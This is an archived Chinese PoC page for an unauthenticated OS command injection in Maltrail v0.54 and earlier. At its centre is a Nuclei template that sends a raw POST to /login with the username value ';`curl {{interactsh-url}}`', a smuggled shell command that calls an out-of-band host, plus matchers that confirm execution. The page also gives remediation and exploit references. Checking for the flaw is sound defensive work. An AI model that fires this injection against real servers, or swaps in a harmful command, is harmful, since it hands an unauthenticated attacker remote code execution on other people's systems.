---
title: 'maltrail-rce: Maltrail <= v0.54 - Unauthenticated OS Command Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Maltrail
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/maltrail-rce.yaml
biupoc_url: https://poc.biu.life/ti/ikrFOkhmMc8NDY9-dW6R_uKl4M6LQXN3OQTBZ6yo7HxCafNVV0sEYnjv_Pl3YLjrT9ubIGjchL79sD4u0eO8eMTGWC2OGkRz8Stv4nuVO4lZZUzRSzh7aA
references:
- https://github.com/spookier/Maltrail-v0.53-Exploit
- https://huntr.com/bounties/be3c5204-fbd9-448d-b97c-96a8d2941e87
- https://nvd.nist.gov/vuln/detail/CVE-2025-34073
- https://www.rapid7.com/db/modules/exploit/unix/http/maltrail_rce/
- https://securitylit.medium.com/exploiting-maltrail-v0-53-unauthenticated-remote-code-execution-rce-66d0666c18c5
- https://vulncheck.com/advisories/stamparm-maltrail-rce
- https://gist.github.com/emadshanab/5a22b8f3c0f3de25addc70344d0dc2f3
- https://github.com/rvizx/maltrail-rce
- https://github.com/advisories/GHSA-6655-8f3g-xp52
- https://github.com/apaz-dev/Maltrail-v0.53-RCE
---

# maltrail-rce: Maltrail <= v0.54 - Unauthenticated OS Command Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ikrFOkhmMc8NDY9-dW6R_uKl4M6LQXN3OQTBZ6yo7HxCafNVV0sEYnjv_Pl3YLjrT9ubIGjchL79sD4u0eO8eMTGWC2OGkRz8Stv4nuVO4lZZUzRSzh7aA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Maltrail
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The subprocess.check_output function in mailtrail/core/http.py contains a command injection vulnerability in the params.get("username")parameter.An attacker can exploit this vulnerability by injecting arbitrary OS commands into the username parameter. The injected commands will be executed with the privileges of the running process. This vulnerability can be exploited remotely without authentication.

## PoC

```yaml
id: maltrail-rce

info:
  name: Maltrail <= v0.54 - Unauthenticated OS Command Injection
  author: pussycat0x
  severity: critical
  description: |
    The subprocess.check_output function in mailtrail/core/http.py contains a command injection vulnerability in the params.get("username")parameter.
    An attacker can exploit this vulnerability by injecting arbitrary OS commands into the username parameter. The injected commands will be executed with the privileges of the running process. This vulnerability can be exploited remotely without authentication.
  remediation: Fixed in 0.55 Version
  reference:
    - https://huntr.dev/bounties/be3c5204-fbd9-448d-b97c-96a8d2941e87/
    - https://github.com/stamparm/maltrail/commit/a299967318cc226c18a6a07d1be708e3f21edd39
  metadata:
    verified: true
    max-request: 1
    fofa-query: "Server: Maltrail"
  tags: huntr,maltrail,rce,oast,oos,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest
        Origin: {{RootURL}}
        Referer: {{RootURL}}

        username=;`curl {{interactsh-url}}`

    matchers:
      - type: dsl
        dsl:
          - contains(body,'Login failed')
          - contains(interactsh_protocol,'dns')
          - contains(content_type, "text/plain")
        condition: and
# digest: 4b0a00483046022100e0c4bb606a59eabf1b8f3baa24202feb10887bb349517a4b20f3266234a7f8dd022100a44f340f52859af4b954b94a5d683828de48d442c3d06be9706591e711370f54:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_maltrail-rce-maltrail-v0-54-unauthenticated-os-command-injection.yaml`](../../pocs/2025/2025_maltrail-rce-maltrail-v0-54-unauthenticated-os-command-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/maltrail-rce.yaml
- https://github.com/spookier/Maltrail-v0.53-Exploit
- https://huntr.com/bounties/be3c5204-fbd9-448d-b97c-96a8d2941e87
- https://nvd.nist.gov/vuln/detail/CVE-2025-34073
- https://www.rapid7.com/db/modules/exploit/unix/http/maltrail_rce/
- https://securitylit.medium.com/exploiting-maltrail-v0-53-unauthenticated-remote-code-execution-rce-66d0666c18c5
- https://vulncheck.com/advisories/stamparm-maltrail-rce
- https://gist.github.com/emadshanab/5a22b8f3c0f3de25addc70344d0dc2f3
- https://github.com/rvizx/maltrail-rce
- https://github.com/advisories/GHSA-6655-8f3g-xp52
- https://github.com/apaz-dev/Maltrail-v0.53-RCE
